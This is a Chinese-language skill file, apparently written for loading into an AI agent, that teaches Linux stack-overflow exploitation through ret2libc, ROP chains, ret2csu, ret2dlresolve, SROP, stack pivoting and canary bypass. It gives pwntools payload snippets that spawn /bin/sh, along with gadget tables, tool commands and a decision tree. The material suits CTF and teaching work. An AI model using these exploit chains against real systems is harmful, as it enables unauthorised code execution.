---
name: stack-overflow-and-rop
description: >-
  栈溢出与 ROP 实战手册。当利用 Linux 用户态二进制中的缓冲区溢出，通过覆盖返回地址、ROP 链、ret2libc、ret2csu、ret2dlresolve 或 SROP 劫持控制流时使用。
---

# SKILL：栈溢出与 ROP — 专家攻击手册

> **AI LOAD INSTRUCTION**：专家级基于栈的利用技术。涵盖经典缓冲区溢出、return-to-libc、ROP 链构建、ret2csu、ret2dlresolve、SROP、栈迁移以及 canary 绕过。提炼自 ctf-wiki advanced-rop、真实世界 CVE 和 CTF 竞赛模式。基础模型经常遗漏受约束条件下 gadget 选择的细微之处。

## 0. 相关路由

- [format-string-exploitation](../format-string-exploitation/SKILL.md) — 在触发溢出前通过格式化字符串泄露 canary/libc/PIE 基址
- [binary-protection-bypass](../binary-protection-bypass/SKILL.md) — 系统性绕过 NX、ASLR、PIE、canary、RELRO
- [arbitrary-write-to-rce](../arbitrary-write-to-rce/SKILL.md) — 将写原语（GOT、hooks、vtable）转化为代码执行
- [heap-exploitation](../heap-exploitation/SKILL.md) — 当漏洞位于堆而非栈时

### 高级参考

当你需要以下内容时，加载 [ROP_ADVANCED_TECHNIQUES.md](./ROP_ADVANCED_TECHNIQUES.md)：
- 针对无二进制远程服务的盲 ROP（BROP）方法论
- 用于 32 位系统上 ASLR 绕过的 ret2vdso
- 用于 PIE 绕过的部分覆盖技术
- JOP / COP 替代代码复用范式

---

## 1. 栈布局基础

```
High Address
┌─────────────────────┐
│   ...  (caller)     │
├─────────────────────┤
│   Return Address    │  ← overwrite target (EIP/RIP control)
├─────────────────────┤
│   Saved EBP/RBP     │  ← overwrite for stack pivoting
├─────────────────────┤
│   Canary (if enabled)│
├─────────────────────┤
│   Local Variables    │  ← buffer starts here
├─────────────────────┤
│   ...               │
└─────────────────────┘
Low Address
```

| 元素 | x86（32 位） | x86-64（64 位） |
|---|---|---|
| 返回地址大小 | 4 字节 | 8 字节 |
| 保存的帧指针 | 4 字节（EBP） | 8 字节（RBP） |
| Canary 大小 | 4 字节 | 8 字节 |
| 调用约定 | 参数在栈上 | RDI、RSI、RDX、RCX、R8、R9，然后栈 |
| 系统调用指令 | `int 0x80` | `syscall` |

---

## 2. RETURN-TO-LIBC

当启用 NX（栈不可执行）时，将执行重定向到 libc 函数。

### 经典 ret2libc（32 位）

```python
payload = b'A' * offset
payload += p32(system_addr)
payload += p32(exit_addr)      # fake return address for system()
payload += p32(binsh_addr)     # arg1: "/bin/sh"
```

### ret2libc（64 位）— 需要 gadget 来传递参数

```python
pop_rdi = elf_base + 0x401234  # pop rdi; ret
payload = b'A' * offset
payload += p64(pop_rdi)
payload += p64(binsh_addr)
payload += p64(system_addr)
```

### Libc 基址泄露方法

| 方法 | 技术 | 适用时机 |
|---|---|---|
| puts@plt(puts@GOT) | 泄露已解析的 libc 地址 | GOT 已解析、puts 在 PLT 中 |
| write@plt(1, read@GOT, 8) | 通过 write 系统调用泄露 | write 可用 |
| printf("%s", GOT_entry) | 通过格式化字符串泄露 | printf 可控 |
| 部分覆盖 | 覆盖返回地址低字节以到达泄露 gadget | 启用 PIE、已知低 12 位 |

```python
# Typical leak pattern
rop = b'A' * offset
rop += p64(pop_rdi) + p64(elf.got['puts'])
rop += p64(elf.plt['puts'])
rop += p64(main_addr)  # return to main for second payload

io.sendline(rop)
leak = u64(io.recvline().strip().ljust(8, b'\x00'))
libc_base = leak - libc.symbols['puts']
```

### one_gadget — 单 gadget RCE

```bash
$ one_gadget /path/to/libc.so.6
0x4f3d5  execve("/bin/sh", rsp+0x40, environ)
  constraints: rsp & 0xf == 0, rcx == NULL
0x4f432  execve("/bin/sh", rsp+0x40, environ)
  constraints: [rsp+0x40] == NULL
```

必须满足约束条件 —— 使用前检查寄存器/栈状态。

---

## 3. ROP 链构建

### 工具对比

| 工具 | 优势 | 命令 |
|---|---|---|
| ROPgadget | 全面搜索、链生成 | `ROPgadget --binary elf --ropchain` |
| ropper | 语义搜索、JOP/COP 支持 | `ropper -f elf --search "pop rdi"` |
| pwntools ROP | 自动化链构建 | `rop = ROP(elf); rop.call('system', ['/bin/sh'])` |
| xrop | 快速 gadget 搜索 | `xrop -r elf` |

### 基本 Gadget 模式

| 用途 | Gadget | 使用场景 |
|---|---|---|
| 设置 RDI（arg1） | `pop rdi; ret` | 大多数函数调用 |
| 设置 RSI（arg2） | `pop rsi; pop r15; ret` | 双参数函数 |
| 设置 RDX（arg3） | `pop rdx; ret`（罕见） | 三参数函数，使用 ret2csu |
| 系统调用 | `syscall; ret` | 直接系统调用 |
| 栈迁移 | `leave; ret` | 将 RSP 移到可控缓冲区 |
| 对齐栈 | `ret`（单个 ret gadget） | 修复 movaps 所需的 16 字节对齐 |

**x86-64 栈对齐**：`system()` 等 libc 函数使用 `movaps`，要求 RSP % 16 == 0。如果对齐不对，在调用前插入额外的 `ret` gadget。

---

## 4. ret2csu — 通用的三参数控制

`__libc_csu_init` 几乎存在于所有动态链接的 ELF 二进制中，并提供最多 3 个参数的可控调用。

```nasm
; Gadget 1 (csu_init + 0x3a): pop registers
pop rbx     ; 0
pop rbp     ; 1
pop r12     ; call target (function pointer address)
pop r13     ; arg3 (rdx)
pop r14     ; arg2 (rsi)
pop r15     ; arg1 (edi = r15d)
ret

; Gadget 2 (csu_init + 0x20): controlled call
mov rdx, r13
mov rsi, r14
mov edi, r15d    ; NOTE: only sets edi (32-bit), not full rdi
call [r12 + rbx*8]
add rbx, 1
cmp rbp, rbx
jne <loop>
; falls through to gadget 1 again
```

**关键约束**：r12 必须指向目标函数的**指针**（例如 GOT 条目），而非函数地址本身。设置 `rbx=0`、`rbp=1` 以跳过循环。

---

## 5. ret2dlresolve

伪造 ELF 动态链接结构，以在无 libc 泄露的情况下解析任意函数（例如 `system`）。

### 攻击流程

1. 控制执行流调用 `_dl_runtime_resolve(link_map, reloc_offset)`
2. 在已知可写地址伪造 `Elf_Rel`，指向伪造的 `Elf_Sym`
3. 伪造 `Elf_Sym`，使 `st_name` 指向伪造字符串 `"system\x00"`
4. 设置 `reloc_offset`，使解析器使用伪造的结构
5. 将参数（`/bin/sh`）放在栈上或已知缓冲区中

```python
# pwntools automation (recommended)
from pwntools import *
rop = ROP(elf)
dlresolve = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"])
rop.read(0, dlresolve.data_addr)
rop.ret2dlresolve(dlresolve)
io.sendline(rop.chain())
io.sendline(dlresolve.payload)
```

### 32 位与 64 位差异

| 方面 | 32 位 | 64 位 |
|---|---|---|
| 重定位类型 | `Elf32_Rel`（8 字节） | `Elf64_Rela`（24 字节） |
| 符号表项 | `Elf32_Sym`（16 字节） | `Elf64_Sym`（24 字节） |
| 对齐 | 宽松 | 严格（必须满足 `ndx = (reloc_offset) / sizeof(Elf64_Rela)`，然后 `sym = symtab[ndx]`） |
| 版本检查 | 通常可跳过 | `VERSYM[sym_index]` 必须有效或为 0 |

---

## 6. SROP — 面向 Sigreturn 的编程

滥用 `sigreturn` 系统调用，从栈上的伪造 Signal Frame **一次性设置所有寄存器**。

```python
from pwn import *
frame = SigreturnFrame()
frame.rax = constants.SYS_execve  # 59
frame.rdi = binsh_addr
frame.rsi = 0
frame.rdx = 0
frame.rip = syscall_ret_addr
frame.rsp = new_stack_addr  # optional pivot

payload = b'A' * offset
payload += p64(pop_rax_ret) + p64(15)  # SYS_rt_sigreturn = 15
payload += p64(syscall_ret)
payload += bytes(frame)
```

**何时使用**：gadget 有限、没有 `pop rdx`、静态二进制，或需要将栈迁移到任意地址。

---

## 7. 栈迁移

当溢出长度有限时，将栈指针移动到攻击者控制的缓冲区。

| 技术 | Gadget | 前置条件 |
|---|---|---|
| `leave; ret` | `mov rsp, rbp; pop rbp; ret` | 控制保存的 RBP 指向伪造栈 |
| `xchg rsp, rax; ret` | 交换 RSP 与 RAX | 控制 RAX（通过 gadget 链） |
| `pop rsp; ret` | 直接控制 RSP | 罕见但强大 |
| SROP 迁移 | 在 SigreturnFrame 中设置 RSP | 只需 sigreturn gadget |

### leave;ret 迁移模式

```
Overflow: [AAAA...][fake_rbp → buf][leave_ret_addr]
  1st leave: rsp = rbp → fake_rbp;  pop rbp → *fake_rbp
  1st ret:   rip = leave_ret_addr
  2nd leave: rsp = new_rbp → buf+8; pop rbp → *(buf)
  2nd ret:   rip = *(buf+8) → start of ROP chain in buf
```

---

## 8. CANARY 绕过

| 技术 | 条件 | 方法 |
|---|---|---|
| 暴力枚举 | `fork()` 服务（子进程 canary 相同） | 逐字节（64 位需 256 × 7 = 1792 次尝试） |
| 格式化字符串泄露 | 存在 printf(user_input) | `%N$p` 从栈读取 canary |
| 栈读取 | 单字节溢出或部分读取 | 覆盖 canary 空字节，通过错误/输出读取 |
| 线程 canary | 溢出可到达 TLS | 同时覆盖 TLS 中的 `stack_guard`（位于 `fs:[0x28]`） |
| 信息泄露 | 未初始化栈变量泄露 | canary 包含在泄露数据中 |

---

## 9. 工具快速参考

```bash
checksec ./binary                          # Show protections (NX, canary, PIE, RELRO)
ROPgadget --binary ./binary --ropchain     # Auto-generate ROP chain
ropper -f ./binary --search "pop rdi"      # Semantic gadget search
one_gadget ./libc.so.6                     # Find one-shot RCE gadgets
pwn template ./binary --host x --port y    # Generate pwntools exploit skeleton
```

---

## 10. 决策树

```
Binary has stack overflow?
├── checksec: NX disabled?
│   └── YES → shellcode on stack, ret to buffer (ret2shellcode)
│   └── NO (NX enabled) →
│       ├── Canary enabled?
│       │   ├── YES → fork() server? → brute-force canary
│       │   │         format string? → leak canary
│       │   │         info leak?     → read canary
│       │   └── NO → proceed to ROP
│       ├── ASLR/PIE enabled?
│       │   ├── PIE → leak code base (partial overwrite last 12 bits, or info leak)
│       │   ├── ASLR only → leak libc base (puts@GOT, write@GOT)
│       │   └── Neither → addresses known, direct ROP
│       ├── Can leak libc?
│       │   ├── YES → ret2libc (system/execve) or one_gadget
│       │   └── NO → ret2dlresolve (forge resolution) or SROP
│       ├── Need 3+ args but no pop rdx?
│       │   └── ret2csu or SROP
│       ├── Overflow too short for full chain?
│       │   └── Stack pivot (leave;ret, xchg rsp)
│       ├── Static binary (no libc)?
│       │   └── SROP + syscall chain (execve via sigreturn)
│       └── Full RELRO?
│           └── Cannot overwrite GOT → target __free_hook, __malloc_hook,
│               or _IO_FILE vtable (see ../arbitrary-write-to-rce/)
```
